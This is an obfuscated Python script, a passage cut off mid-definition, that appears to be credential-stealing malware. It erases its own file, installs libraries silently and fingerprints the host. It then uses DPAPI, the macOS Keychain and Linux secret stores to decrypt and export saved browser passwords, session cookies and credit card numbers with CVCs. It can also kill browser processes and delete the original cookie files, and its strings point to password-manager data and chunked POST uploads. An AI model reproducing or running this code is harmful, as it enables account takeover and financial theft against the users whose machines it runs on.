D0=',./,./,./'
C_='target'
Cz='python'
Cy='firefox_profile_count'
Cx='inz_ext_count'
Cw='dump_ext_count'
Cv='ext_count'
Cu='cred_count'
Ct='pc_info'
Cs='pc_login'
Cr='pc_name'
Cq='channel'
Cp='chunk_name'
Co='chunk_total'
Cn='chunk_index'
Cm='chunk_id'
Cl='platform'
Ck='application/octet-stream'
Cj='%APPDATA%'
Ci='/mnt/*/Users/*/AppData/Local/RememBear'
Ch='/mnt/*/Users/*/AppData/Roaming/RememBear'
Cg='~/Library/Application Support/RememBear'
Cf='AppData\\Local\\RememBear'
Ce='AppData\\Roaming\\RememBear'
Cd='*.sqlite-shm'
Cc='*.sqlite-wal'
Cb='*.sqlite'
Ca='/blob_storage/'
CZ='/code cache/'
CY='/gpucache/'
CX='/caches/'
CW='/cache/'
CV='microsoft-edge'
CU='google-chrome'
CT='Brave-Browser'
CS='User Data'
CR='Web Data'
CQ='Network'
CP='storeId'
CO='session'
CN='httpOnly'
CM='hostOnly'
CL='expirationDate'
CK='domain'
CJ='no_restriction'
CI='unspecified'
CH='strict'
CG='jeepney'
CF='.sqlite'
CE=' UUID=\\"(.+?)\\"'
CD='Hardware UUID: (.*)'
CC="'/UUID/ { print $3; }'"
CB='SPHardwareDataType'
CA='%SystemRoot%\\System32\\Wbem\\wmic'
C9="name='"
C8='portalocker error: '
C7='_target'
C6='reconfigure'
Bn='-nodel'
Bm='POST'
Bl='StickyPassword'
Bk='bnfdmghkeppfadphbnkjcicejfepnbfe'
Bj='cookies.sqlite'
Bi='logins.json'
Bh='key4.db'
Bg='Edge'
Bf='Microsoft Edge'
Be='close'
Bd='bsd'
Bc='%Y-%m-%d %H:%M:%S'
Bb='-fc'
Ba='/tmp/.pip'
BZ=bytes
BJ='-tt'
BI='spf'
BH='login-db'
BG='uuid'
BF='client_id'
BE='body'
BD='status'
BC='LastPass'
BB='Brave'
BA='Chrome'
B9='secretstorage'
B8='-f'
B7='get'
B6='useraccount'
B5=range
B4=ValueError
B3=getattr
As='%USERPROFILE%'
Ar='RememBear'
Aq='Dashlane'
Ap='1Password'
Ao='\\AppData\\Local\\Application Data\\'
An='/AppData/Local/Application Data/'
Am='sameSite'
Al='value'
Ak=' Profile'
Aj='Profile '
Ai='Default'
Ah='-a'
Ag='-pip'
Af=dict
AU='Bitwarden'
AT='secure'
AS='rb'
AR='name'
AQ=enumerate
AP=staticmethod
AO=list
AI='NordPass'
AH=set
AG=isinstance
AF=hasattr
AA='app'
A9='error'
A8='replace'
A2='cygwin'
A1='\n'
A0=print
w='ignore'
v='sid'
u='linux'
r=b''
n='utf8'
m='path'
h='utf-8'
g=int
c='**'
Z='darwin'
X='w'
W=RuntimeError
T=open
P='win32'
L=''
J=len
I=str
H=False
G=None
E=Exception
D=True
import sys as F,subprocess as Q,os as A,platform as D1,socket,getpass as Bo,uuid,traceback as Y
from sys import argv as R
import datetime as A3,json as a,base64 as At,glob as B,shutil as x,tempfile as D2,time as i,threading as BK,re,hashlib as o,sqlite3 as AV,urllib.request,urllib.parse
from pathlib import Path as AW
try:
	if AF(F.stdout,C6):F.stdout.reconfigure(encoding=h,errors=A8)
	if AF(F.stderr,C6):F.stderr.reconfigure(encoding=h,errors=A8)
except E:pass
if F.platform==P:import ctypes as K;from ctypes import wintypes as U
elif F.platform.startswith(u):F.path.insert(0,Ba)
else:F.path.append(Ba)
if R[0]=='-c':Bp=D;p=H
else:
	Bp=H;D3=A.path.basename(R[0]);p=D3=='1.py'
	if p==H:
		try:A.remove(R[0]);A0(f"deleted: {R[0]}")
		except E as S:A0(f"Failed to delete: {R[0]}: {S}")
AB=p or'--debug'in R
AJ=B3(urllib.request.Request,'_V',G)
if not AJ:AJ='0'
q=B3(urllib.request.Request,'_F',G)
AX=B3(urllib.request.Request,C7,G)
if not AX:F.exit()
A4=socket.gethostname()
if F.platform==Z:
	if A4.startswith('192.168.')or A4.startswith('Mac-')and A4.endswith('.lan'):A4='Mac'
try:A5=Bo.getuser()
except:A5=A.getlogin()
Au=D1.platform()
Av=F.executable
def C(message=L,only_debug_mode=H):
	A=message
	if not only_debug_mode or AB:A0(A)
	return A
def j(lib_name):
	H='install';G='pip';A=lib_name
	try:Q.check_call([Av,'-m',G,H,A],stdout=Q.DEVNULL,stderr=Q.DEVNULL)
	except E as B:
		if F.platform==P:C(Y.format_exc(),D);C(f"<ERROR> Failed to install pip:{A}: "+I(B))
		else:
			try:Q.check_call([Av,'-m',G,H,A,'--target',Ba],stdout=Q.DEVNULL,stderr=Q.DEVNULL)
			except E as B:C(Y.format_exc(),D);C(f"<ERROR> Failed to install pip:{A}: "+I(B))
def exit():
	if q is not G and q!=L:
		if F.platform==P:B=A.path.expandvars(rf"%LOCALAPPDATA%\Temp\{q}")
		else:B=f"/tmp/{q}"
		with T(B,X)as C:C.write(q)
	F.exit()
if p==H or Ag in R:j('portalocker')
global D4
try:
	if F.platform==P:Bq=A.path.expandvars('%LOCALAPPDATA%\\Temp');A.makedirs(Bq,exist_ok=D);Br=A.path.join(Bq,'tmp7A863DD1.tmp')
	else:Br=f"/tmp/tmp7A863DD1.tmp"
	D5=T(Br,X);import portalocker as Aw
	try:D4=Aw.lock(D5,Aw.LOCK_EX|Aw.LOCK_NB)
	except Aw.exceptions.LockException as b:C('Already running! '+I(b));exit()
except AttributeError as b:C(C8+I(b))
except ModuleNotFoundError as b:C(C8+I(b))
except E as b:C('Seems already running! '+I(b));exit()
try:AY=I(uuid.UUID(int=uuid.getnode()))
except E as b:AY=I(b);C(Y.format_exc(),D);C(f"failed to get UUID: {b}")
try:
	if F.platform==P:
		try:
			try:M=Q.check_output(['wmic',B6,'where',C9+A5+"'",B7,v],universal_newlines=D)
			except:M=Q.check_output([A.path.expandvars(CA),B6,'where',C9+A5+"'",B7,v],universal_newlines=D)
			M=M.replace(A1,L).replace('SID',L).replace(' ',L).rsplit('-',1)[0]
			if not M:
				try:M=Q.check_output(['wmic',B6,B7,v],universal_newlines=D)
				except:M=Q.check_output([A.path.expandvars(CA),B6,B7,v],universal_newlines=D)
				M=M.replace('SID',L).strip().split(A1)[0].rsplit('-',1)[0]
				if not M:A0(f"SID is empty, try again: {M}");raise E('sid is empty')
		except:j('pywin32');import win32security as Bs;M,Dc,Dd=Bs.LookupAccountName(G,A5);M=Bs.ConvertSidToStringSid(M).rsplit('-',1)[0]
	else:
		try:M=Q.check_output(['system_profiler',CB,'|','awk',CC],universal_newlines=D);y=re.search(CD,M);M=y.group(1)
		except:
			try:M=Q.check_output(['/usr/sbin/system_profiler',CB,'|','awk',CC],universal_newlines=D);y=re.search(CD,M);M=y.group(1)
			except:
				try:
					M=Q.check_output(['blkid'],universal_newlines=D);BL=M.split(A1)
					for BM in BL:
						y=re.findall(CE,BM)
						if y:M=y[0];break
				except:
					M=Q.check_output(['/usr/sbin/blkid'],universal_newlines=D);BL=M.split(A1)
					for BM in BL:
						y=re.findall(CE,BM)
						if y:M=y[0];break
except E as b:M=f"ERROR: {b}";C(Y.format_exc(),D);C(f"failed to get SID: {b}")
if p==H or Ag in R:j('requests');j('pyzipper')
if Bb in R or B8 in R:
	if F.platform==P:
		def AZ(process_name):
			A=process_name;A=A+'.exe'
			try:Q.run(['taskkill','/f','/im',A])
			except:pass
	else:
		if p==H or Ag in R:j('psutil')
		import psutil as Ax
		def AZ(process_name):
			D='pid';B=process_name
			try:
				for A in Ax.process_iter([D,AR]):
					if A.info[AR]==B:A.kill();C(f"Killed '{B}' with PID {A.info[D]}.");A.wait(timeout=3);return
			except Ax.NoSuchProcess:pass
			except Ax.AccessDenied:C(f"Permission denied to kill process '{B}' with PID {A.info[D]}.")
			except Ax.TimeoutExpired:C(f"Process '{B}' with PID {A.info[D]} did not terminate in time.")
			except E as F:C(f"Error to kill '{B}' with PID {A.info[D]}: {F}")
else:
	def AZ(process_name):0
def N(source,dest):
	B=dest;A=source
	try:
		if F.platform==P:Q.run(['copy',A,B,'/y'],stdout=Q.DEVNULL,check=D,shell=D)
		else:x.copy2(A,B)
		return D
	except E as G:C(f"Error to copy '{A}' to '{B}': {G}");return H
def d(source,dest):
	C=source;B=dest
	if F.platform==P:Q.run(['xcopy',C,B,'/s/e/c/i/q/h/r/y'],stdout=Q.DEVNULL,check=D)
	elif F.version_info>=(3,8):x.copytree(C,B,dirs_exist_ok=D)
	else:
		if A.path.exists(B):x.rmtree(B)
		x.copytree(C,B)
def k(text,length=8):return o.md5(text.encode()).hexdigest().upper()[-length:]
def Bt(file_path,length=8):
	A=o.md5()
	with T(file_path,AS)as B:
		for C in iter(lambda:B.read(4096),r):A.update(C)
	return A.hexdigest().upper()[-length:]
def BN(millis):
	A=millis
	if A==G or A==L:return
	return A3.datetime.fromtimestamp(A,A3.timezone.utc).strftime(Bc)
class Aa:
	def __init__(A,database_file,try_legacy_first=H):
		A.__database_file=database_file;A.__temp_file=G;A.__connection=G;A.__methods=[A.__sqlite3_connect_readonly,A.__get_connection_legacy]
		if try_legacy_first:A.__methods.reverse()
	def __enter__(A):return A.get_connection()
	def __exit__(A,exc_type,exc_value,traceback):A.close()
	def __check_connection_ok(A,connection):
		try:connection.cursor().execute('select 1 from sqlite_master');return D
		except AV.OperationalError:return H
	def __sqlite3_connect_readonly(A):
		C=AW(A.__database_file).absolute().as_uri()
		for E in('?mode=ro','?mode=ro&nolock=1','?mode=ro&immutable=1'):
			try:B=AV.connect(C+E,uri=D)
			except AV.OperationalError:continue
			if A.__check_connection_ok(B):return B
	def __get_connection_legacy(A):
		A.__temp_file=D2.NamedTemporaryFile(suffix=CF).name;x.copyfile(A.__database_file,A.__temp_file);B=AV.connect(A.__temp_file)
		if A.__check_connection_ok(B):return B
	def get_connection(A):
		if A.__connection:return A.__connection
		for C in A.__methods:
			B=C()
			if B is not G:A.__connection=B;return B
		raise W('Unable to read database file')
	def cursor(A):return A.connection().cursor()
	def close(B):
		if B.__connection:B.__connection.close()
		if B.__temp_file:
			try:A.remove(B.__temp_file)
			except E:pass
def BO(export_path,load_cookies=H,rename_cookies=H,kill_process=H):
	Ay='osx_keychain';Ax='v10_key';Aw='Opera Safe Storage';Av='v11 keys should only appear on Linux.';Au='Failed to decrypt the cipher text with DPAPI and no AES key.';As='org.kde.KWallet';Ar='/modules/kwalletd5';Aq='org.kde.kwalletd5';Ap='application';Ao='xdg:schema';An='org.freedesktop.Secret.Service';Ae='/org/freedesktop/secrets';Ad='org.freedesktop.secrets';Ac='APPDATA';AM='Opera';AL='opera';AK='renamed';AJ='kwallet';AI='osx';AC='encrypted_value';AA='v11_key';A9='Unable to get key for decryption';A7='env';A5='_error';A4='windows';A1=export_path;A0=b'v11';x='values';v='filename';t='osx_key_user';s='osx_key_service';q='os_crypt_name';o='windows_keys';l='osx_cookies';f='windows_cookies';e='linux_cookies';d='osx_logins';c='windows_logins';b='linux_logins'
	if p==H or Ag in R:j('pycryptodomex')
	import Cryptodome.Cipher;from Cryptodome.Util.Padding import unpad as AN;from Cryptodome.Protocol.KDF import PBKDF2 as A6;from typing import Union
	if F.platform.startswith(u)or Bd in F.platform.lower():
		import contextlib as AU
		try:j(CG);import jeepney as AD;from jeepney.io.blocking import open_dbus_connection as AW;AW();AX=H
		except:j('dbus-python');j('dbus-next');import dbus as y;AX=D
	AE=b'peanuts'
	class S(E):0
	def AY(cipher_text=r,entropy=r,reserved=G,prompt_struct=G,is_key=H):
		class E(K.Structure):_fields_=[('cbData',U.DWORD),('pbData',K.POINTER(K.c_char))]
		F,G,A=map(lambda x:E(J(x),K.create_string_buffer(x)),[cipher_text,entropy,r]);B=K.c_wchar_p();H=1
		if not K.windll.crypt32.CryptUnprotectData(K.byref(F),K.byref(B),K.byref(G),reserved,prompt_struct,H,K.byref(A)):raise W('Failed to decrypt the cipher text with DPAPI')
		D=B.value;C=K.create_string_buffer(g(A.cbData));K.memmove(C,A.pbData,A.cbData);map(K.windll.kernel32.LocalFree,[B,A.pbData])
		if is_key:return D,C.raw
		else:return D,C.value
	def Az(osx_key_service,osx_key_user):
		'Retrieve password used to encrypt cookies from OSX Keychain';I='-s';H='-w';G='-q';F=osx_key_user;D='find-generic-password';C='/usr/bin/security';A=osx_key_service;import re;B=[]
		if F:B.append([C,G,D,H,Ah,F,I,A])
		B.append([C,G,D,H,I,A])
		if F:B.append([C,G,D,H,Ah,F,'-l',A])
		B.append([C,G,D,H,'-l',A])
		try:
			N=Q.Popen([C,D,I,A],stdout=Q.PIPE,stderr=Q.PIPE);J,L=N.communicate();O=(J or r).decode(h,A8)+(L or r).decode(h,A8)
			for P in re.finditer('"acct"<blob>="([^"]*)"',O):
				K=P.group(1)
				if K and K!=F:B.append([C,G,D,H,Ah,K,I,A])
		except E:pass
		for R in B:
			M=Q.Popen(R,stdout=Q.PIPE,stderr=Q.PIPE);J,L=M.communicate()
			if M.returncode==0:return J.strip()
		return AE
	def A_(path):
		B=path
		if not AG(B,Af):B={m:B,A7:Ac}
		return A.path.join(A.getenv(B[A7],L),B[m])
	def B0(paths,os_name):
		'Expands user paths on Linux, OSX, and windows';D=os_name;C=paths;D=D.lower();assert D in[A4,AI,u]
		if not AG(C,AO):C=[C]
		if D==A4:C=map(A_,C)
		else:C=map(A.path.expanduser,C)
		for E in C:
			for F in sorted(B.glob(E)):yield F
	def z(paths,os_name):return AO(B0(paths,os_name))
	def B1(paths,channel=G):
		B=paths;A=channel;A=A or[L]
		if not AG(A,AO):A=[A]
		if not AG(B,AO):B=[B]
		return B,A
	def M(paths,channel=G):
		'Generate paths for chromium based browsers on windows';B=channel;A=paths;A,B=B1(A,B);C=[]
		for D in B:
			for E in A:C.append({A7:'LOCALAPPDATA',m:E.format(channel=D)});C.append({A7:Ac,m:E.format(channel=D)})
		return C
	def AH(data):
		try:return data.decode(h)
		except UnicodeDecodeError:return data
	class Ab:
		def __init__(A,object_path,bus_name,interface):A.__dbus_address=AD.DBusAddress(object_path,bus_name,interface)
		def __enter__(A):A.__connection=AW();return A
		def __exit__(A,exc_type,exc_value,traceback):A.__connection.close()
		def close(A):A.__connection.close()
		def call_method(B,method_name,signature=G,*C):
			D=AD.new_method_call(B.__dbus_address,method_name,signature,C);A=B.__connection.send_and_get_reply(D)
			if A.header.message_type==AD.MessageType.error:raise W(A.body[0])
			return A.body[0]if J(A.body)==1 else A.body
	class B2:
		'Retrieve password used to encrypt cookies from KDE Wallet or SecretService';_APP_ID='browser-cookie3'
		def __init__(A,use_dbus):
			if use_dbus:A.__methods_map={AJ:A.__get_kdewallet_password_dbus,B9:A.__get_secretstorage_item_dbus}
			else:A.__methods_map={AJ:A.__get_kdewallet_password_jeepney,B9:A.__get_secretstorage_item_jeepney}
		def get_password(A,os_crypt_name):
			B=os_crypt_name
			try:return A.__get_secretstorage_password(B)
			except W:pass
			try:return A.__methods_map.get(AJ)(B)
			except W:pass
			return AE
		def __get_secretstorage_password(B,os_crypt_name):
			A=os_crypt_name;C=['chrome_libsecret_os_crypt_password_v2','chrome_libsecret_os_crypt_password_v1']
			for D in C:
				try:return B.__methods_map.get(B9)(D,A)
				except W:pass
			raise W(f"Can not find secret for {A}")
		def __get_secretstorage_item_dbus(I,schema,application):
			D=application
			with AU.closing(y.SessionBus())as E:
				try:B=y.Interface(E.get_object(Ad,Ae,H),An)
				except y.exceptions.DBusException:raise W('The name org.freedesktop.secrets was not provided by any .service files')
				A=B.SearchItems({Ao:schema,Ap:D});A=AO(filter(lambda x:J(x),A))
				if J(A)==0:raise W(f"Can not find secret for {D}")
				A=A[0][0];B.Unlock([A]);C,F=B.OpenSession('plain',y.String(L,variant_level=1));C,C,G,C=B.GetSecrets([A],F)[A];return BZ(G)
		def __get_kdewallet_password_dbus(B,os_crypt_name):
			E=os_crypt_name;D=f"{E.capitalize()} Keys";F=f"{E.capitalize()} Safe Storage"
			with AU.closing(y.SessionBus())as G:
				try:I=G.get_object(Aq,Ar,H)
				except y.exceptions.DBusException:raise W('The name org.kde.kwalletd5 was not provided by any .service files')
				A=y.Interface(I,As);C=A.open(A.networkWallet(),y.Int64(0),B._APP_ID)
				if not A.hasFolder(C,D,B._APP_ID):A.close(C,H,B._APP_ID);raise W(f"KDE Wallet folder {D} not found.")
				J=A.readPassword(C,D,F,B._APP_ID);A.close(C,H,B._APP_ID);return J.encode(h)
		def __get_secretstorage_item_jeepney(H,schema,application):
			D=application;E=[Ae,Ad,An]
			with Ab(*E)as B:
				A=B.call_method('SearchItems','a{ss}',{Ao:schema,Ap:D});A=AO(filter(lambda x:J(x),A))
				if J(A)==0:raise W(f"Can not find secret for {D}")
				A=A[0][0];B.call_method('Unlock','ao',[A]);C,F=B.call_method('OpenSession','sv','plain',('s',L));C,C,G,C=B.call_method('GetSecrets','aoo',[A],F)[A];return G
		def __get_kdewallet_password_jeepney(B,os_crypt_name):
			F='ibs';E=os_crypt_name;D=f"{E.capitalize()} Keys";G=f"{E.capitalize()} Safe Storage"
			with Ab(Ar,Aq,As)as A:
				I=A.call_method('networkWallet');C=A.call_method('open','sxs',I,0,B._APP_ID);J=A.call_method('hasFolder','iss',C,D,B._APP_ID)
				if not J:A.call_method(Be,F,C,H,B._APP_ID);raise W(f"KDE Wallet folder {D} not found.")
				K=A.call_method('readPassword','isss',C,D,G,B._APP_ID);A.call_method(Be,F,C,H,B._APP_ID);return K.encode(h)
	class V:
		'Super class for all Chromium based browsers';UNIX_TO_NT_EPOCH_OFFSET=11644473600
		def __init__(A,browser_name,process_name,login_files=G,cookie_files=G,key_files=G,**B):A.salt=b'saltysalt';A.iv=b' '*16;A.length=16;A.browser_name=browser_name;A.process_name=process_name;A.login_files=login_files;A.cookie_files=cookie_files;A.key_files=key_files;A.__add_key_and_data_files(**B)
		def __add_key_and_data_files(A,linux_logins=G,windows_logins=G,osx_logins=G,linux_cookies=G,windows_cookies=G,osx_cookies=G,windows_keys=G,os_crypt_name=G,osx_key_service=G,osx_key_user=G):
			if F.platform==Z:B=1003;H=Az(osx_key_service,osx_key_user);A.osx_keychain=H;A.v10_key=A6(H,A.salt,A.length,B);C=A.login_files or z(osx_logins,AI);E=A.cookie_files or z(osx_cookies,AI)
			elif F.platform.startswith(u)or Bd in F.platform.lower():H=B2(AX).get_password(os_crypt_name);B=1;A.v10_key=A6(AE,A.salt,A.length,B);A.v11_key=A6(H,A.salt,A.length,B);A.v11_empty_key=A6(r,A.salt,A.length,B);C=A.login_files or z(linux_logins,u);E=A.cookie_files or z(linux_cookies,u)
			elif F.platform==P:
				I=A.key_files or z(windows_keys,A4)
				if I:
					A.key_files=I
					with T(I[0],AS)as J:K=a.load(J);L=K['os_crypt']['encrypted_key'].encode(h);M=At.standard_b64decode(L)[5:];N,A.v10_key=AY(M,is_key=D)
				else:A.v10_key=G
				C=A.login_files;E=A.cookie_files
				if not C:C=z(windows_logins,A4)
				if not E:E=z(windows_cookies,A4)
			else:raise W(f"OS not recognized: {F.platform}")
			A.cookie_files=E;A.login_files=C
		@AP
		def _decrypt_windows_chromium(value,encrypted_value):
			B=encrypted_value;A=value
			if J(A)!=0:return A
			if B==r:return L
			D,C=AY(B);assert AG(C,BZ);return C.decode(encoding=n,errors=w)
		def _decrypt(B,value,encrypted_value):
			C=value;A=encrypted_value
			if F.platform==P:
				try:return B._decrypt_windows_chromium(C,A)
				except W:
					if not B.v10_key:raise S(Au)
					A=A[3:];D,E=A[:12],A[-16:];G=Cryptodome.Cipher.AES.new(B.v10_key,Cryptodome.Cipher.AES.MODE_GCM,nonce=D)
					try:H=G.decrypt_and_verify(A[12:-16],E)
					except B4:raise S(A9)
					return H.decode(encoding=n,errors=w)
			if C or A[:3]not in[A0,b'v10']:return C
			if not AF(B,AA):assert A[:3]!=A0,Av
			I=(B.v11_key,B.v11_empty_key)if A[:3]==A0 else(B.v10_key,);A=A[3:]
			for J in I:
				K=Cryptodome.Cipher.AES.new(J,Cryptodome.Cipher.AES.MODE_CBC,B.iv)
				try:L=AN(K.decrypt(A),Cryptodome.Cipher.AES.block_size);return L.decode(encoding=n,errors=w)
				except B4:pass
			raise S(A9)
		def _decrypt_cookie24(B,value,encrypted_value):
			C=value;A=encrypted_value
			if F.platform==P:
				if not B.v10_key:raise S(Au)
				A=A[3:];D,E=A[:12],A[-16:];G=Cryptodome.Cipher.AES.new(B.v10_key,Cryptodome.Cipher.AES.MODE_GCM,nonce=D)
				try:H=G.decrypt_and_verify(A[12:-16],E)
				except B4:raise S(A9)
				return H.decode(encoding=n,errors=w)
			if C or A[:3]not in[A0,b'v10']:return C
			if not AF(B,AA):assert A[:3]!=A0,Av
			I=(B.v11_key,B.v11_empty_key)if A[:3]==A0 else(B.v10_key,);A=A[3:]
			for J in I:
				K=Cryptodome.Cipher.AES.new(J,Cryptodome.Cipher.AES.MODE_CBC,B.iv)
				try:L=AN(K.decrypt(A)[32:],Cryptodome.Cipher.AES.block_size);return L.decode(encoding=n,errors=w)
				except B4:pass
			raise S(A9)
		@AP
		def convert_chrome_time(chrome_time):return(A3.datetime(1601,1,1)+A3.timedelta(microseconds=chrome_time)).strftime(Bc)
		def export_passwords(B):
			R='date_last_used';Q='date_created';M='password_value';N=[]
			for F in B.login_files:
				G={v:F}
				try:
					with Aa(F)as O:
						O.text_factory=AH;H=O.cursor();H.execute('SELECT origin_url, action_url, username_value, password_value, date_created, date_last_used FROM logins ORDER BY date_created');P=[];T=[A[0]for A in H.description]
						for U in H.fetchall():
							A={}
							for(V,W)in AQ(T):A[W]=U[V]
							try:A[M]=B._decrypt(L,A[M])
							except S as K:continue
							A[Q]=B.convert_chrome_time(A[Q]);A[R]=B.convert_chrome_time(A[R])
							if J(A[M])>0:P.append(A)
						G[x]=P
				except E as K:
					if'no such table: logins'in I(K):continue
					if AB:C(f"failed to get passwords from {F}: {K}",D);G[A5]=Y.format_exc()
				N.append(G)
			return N
		def export_passwords_to_file(G,export_path):
			H=export_path;I=G.export_passwords()
			if J(I)==0:return
			A.makedirs(H,exist_ok=D)
			for C in I:
				E=C[v];del C[v]
				if x in C:F=C[x]
				else:F=C
				if J(F)==0:continue
				K=A.path.dirname(E);B=A.path.basename(K)
				if B==Ai:B=0
				elif B.startswith(Aj):B=B[8:]
				elif B.endswith(Ak):B=B[:-8]
				E=A.path.join(H,f"login-{G.browser_name}-{B}-{k(K)}.json")
				with T(E,X)as L:L.write(a.dumps(F,indent=4))
		def export_cookies(K,rename_cookie=H):
			T=[]
			for B in K.cookie_files:
				R=rename_cookie;G=f"{B}~{g(i.time())}"
				if not N(B,G):C(f"failed to create a copied cookie file: {G}",D);G=B
				J={v:B}
				try:
					with Aa(G)as U:
						U.text_factory=AH;L=U.cursor();M=0
						try:
							O=L.execute("select value from meta where key = 'version';").fetchone()
							if O:M=g(O[0])
							else:C('cookie database version not found in meta table')
						except AV.OperationalError:C('cookie database is missing meta table')
						if F.platform==P and M>=24:raise S(f"win32_cookie_database_version = {M}")
						L.execute('SELECT * FROM cookies');V=[];W=[A[0]for A in L.description]
						for O in L.fetchall():
							I={}
							for(X,Z)in AQ(W):I[Z]=O[X]
							try:I[AC]=K._decrypt(I[Al],I[AC])if M<24 else K._decrypt_cookie24(I[Al],I[AC])
							except S as Q:continue
							V.append(I)
						J[x]=V
				except S as Q:
					R=H
					if AB:C(f"failed to get cookies from {B}: {Q}",D);J[A5]=Y.format_exc()
				except E as Q:
					R=H
					if AB:C(f"failed to get cookies from {B}: {Q}",D);J[A5]=Y.format_exc()
				if R:
					try:A.remove(B);C(f"Cookie file renamed to {G}");J[AK]=D
					except:C(f"failed to delete original cookie file: {K.cookies_file}")
				elif G!=B:
					try:A.remove(G)
					except:C(f"failed to delete copied cookie file: {G}")
				T.append(J)
			return T
		def export_cookies_to_file(M,export_path,rename_cookie=H):
			Y='is_secure';W='expires_utc';P=export_path;O='samesite';Q=M.export_cookies(rename_cookie)
			if J(Q)==0:return
			A.makedirs(P,exist_ok=D)
			for F in Q:
				Z=F[v];del F[v]
				if x in F:
					K=[]
					for B in F[x]:
						R=B['host_key']
						if B[W]==0:S=G
						else:S=B[W]/1000000-V.UNIX_TO_NT_EPOCH_OFFSET
						b=R[0]!='.';c=B['is_httponly']!=0;d=B[AR];e=B[m]
						if B[O]==1:L='lax'
						elif B[O]==2:L=CH
						elif B[O]==-1:L=CI
						else:L=CJ
						if Y in B:U=B[Y]!=0
						elif AT in B:U=B[AT]!=0
						f=B[AC];K.append({CK:R,CL:S,CM:b,CN:c,AR:d,m:e,Am:L,AT:U,CO:H,CP:'0',Al:f})
				else:K=F
				if J(K)==0:continue
				g=AK in F and F[AK];I=A.path.dirname(Z)
				if A.path.basename(I)==CQ:I=A.path.dirname(I)
				E=A.path.basename(I)
				if E==Ai:E=0
				elif E.startswith(Aj):E=E[8:]
				elif E.endswith(Ak):E=E[:-8]
				if g:N=f"cookie-{M.browser_name}-{E}-{k(I)}-re.json"
				else:N=f"cookie-{M.browser_name}-{E}-{k(I)}.json"
				with T(A.path.join(P,N),X)as h:h.write(a.dumps(K,indent=4))
				C(f"Export cookie: {I} -> {N}",D)
		def export_cards(Q):
			Z='last_updated_timestamp';X='use_date';W='date_modified';N='value_encrypted';M='card_number_encrypted';T=[]
			for a in Q.login_files:
				K=A.path.join(A.path.dirname(a),CR)
				if not A.path.isfile(K):continue
				O={v:K}
				try:
					with Aa(K)as U:
						U.text_factory=AH;R=U.cursor();R.execute('SELECT * FROM credit_cards LEFT JOIN local_stored_cvc ON credit_cards.guid=local_stored_cvc.guid ORDER BY use_date');V=[];b=[A[0]for A in R.description]
						for c in R.fetchall():
							B={}
							for(d,e)in AQ(b):B[e]=c[d]
							if B[M]!=G and J(B[M])>0:
								if B[M][:3]==b'v20'and F.platform==P:continue
								try:B[M]=Q._decrypt(L,B[M])
								except S as H:continue
							if B[N]!=G and J(B[N])>0:
								try:B[N]=Q._decrypt(L,B[N])
								except E as H:B[N]=I(H)
							B[W]=BN(B[W]);B[X]=BN(B[X]);B[Z]=BN(B[Z]);V.append(B)
						O[x]=V
				except S as H:
					if AB:C(f"failed to get cards from {K}: {H}",D);O[A5]=Y.format_exc()
				except E as H:
					if AB:C(f"failed to get cards from {K}: {H}",D);O[A5]=Y.format_exc()
				T.append(O)
			return T
		def export_cards_to_file(G,export_path):
			H=export_path;I=G.export_cards()
			if J(I)==0:return
			A.makedirs(H,exist_ok=D)
			for C in I:
				E=C[v];del C[v]
				if x in C:F=C[x]
				else:F=C
				if J(F)==0:continue
				K=A.path.dirname(E);B=A.path.basename(K)
				if B==Ai:B=0
				elif B.startswith(Aj):B=B[8:]
				elif B.endswith(Ak):B=B[:-8]
				E=A.path.join(H,f"card-{G.browser_name}-{B}-{k(K)}.json")
				with T(E,X)as L:L.write(a.dumps(F,indent=4))
	class B3(V):
		'Class for Google Chrome'
		def __init__(C,login_files=G,cookie_files=G,key_files=G):A='chrome';B={b:['~/.config/google-chrome*/*/Login Data','~/.var/app/com.google.Chrome/config/google-chrome*/*/Login Data'],c:M(['Google\\Chrome*\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Google/Chrome*/*/Login Data'],e:['~/.config/google-chrome*/*/Cookies','~/.var/app/com.google.Chrome/config/google-chrome*/*/Cookies'],f:M(['Google\\Chrome*\\User Data*\\*\\Cookies','Google\\Chrome*\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Google/Chrome*/*/Cookies'],o:M('Google\\Chrome*\\User Data*\\Local State'),q:A,s:'Chrome Safe Storage',t:BA};super().__init__(browser_name=BA,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**B)
	class B5(V):
		'Class for Chromium'
		def __init__(D,login_files=G,cookie_files=G,key_files=G):B='Chromium';A='chromium';C={b:['~/.config/chromium/*/Login Data','~/.var/app/org.chromium.Chromium/config/chromium/*/Login Data','~/snap/chromium/*/*/Login Data','~/snap/chromium/*/*/*/Login Data'],c:M(['Chromium\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Chromium/*/Login Data'],e:['~/.config/chromium/*/Cookies','~/.var/app/org.chromium.Chromium/config/chromium/*/Cookies','~/snap/chromium/*/*/Cookies','~/snap/chromium/*/*/*/Cookies'],f:M(['Chromium\\User Data*\\*\\Cookies','Chromium\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Chromium/*/Cookies'],o:M('Chromium\\User Data*\\Local State'),q:A,s:'Chromium Safe Storage',t:B};super().__init__(browser_name=B,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**C)
	class B6(V):
		'Class for Opera'
		def __init__(B,login_files=G,cookie_files=G,key_files=G):A={b:['~/.config/opera/Login Data','~/.config/opera-beta/Login Data','~/.config/opera-developer/Login Data','~/.var/app/com.opera.Opera/config/opera/Login Data','~/.var/app/com.opera.Opera/config/opera-beta/Login Data','~/.var/app/com.opera.Opera/config/opera-developer/Login Data','~/.config/opera/*/Login Data','~/.config/opera-beta/*/Login Data','~/.config/opera-developer/*/Login Data','~/.var/app/com.opera.Opera/config/opera/*/Login Data','~/.var/app/com.opera.Opera/config/opera-beta/*/Login Data','~/.var/app/com.opera.Opera/config/opera-developer/*/Login Data'],c:M(['Opera Software\\Opera *\\Login Data','Opera Software\\Opera *\\*\\Login Data','Opera Software\\Opera *\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/com.operasoftware.Opera/Login Data','~/Library/Application Support/com.operasoftware.OperaNext/Login Data','~/Library/Application Support/com.operasoftware.OperaDeveloper/Login Data','~/Library/Application Support/com.operasoftware.Opera/*/Login Data','~/Library/Application Support/com.operasoftware.OperaNext/*/Login Data','~/Library/Application Support/com.operasoftware.OperaDeveloper/*/Login 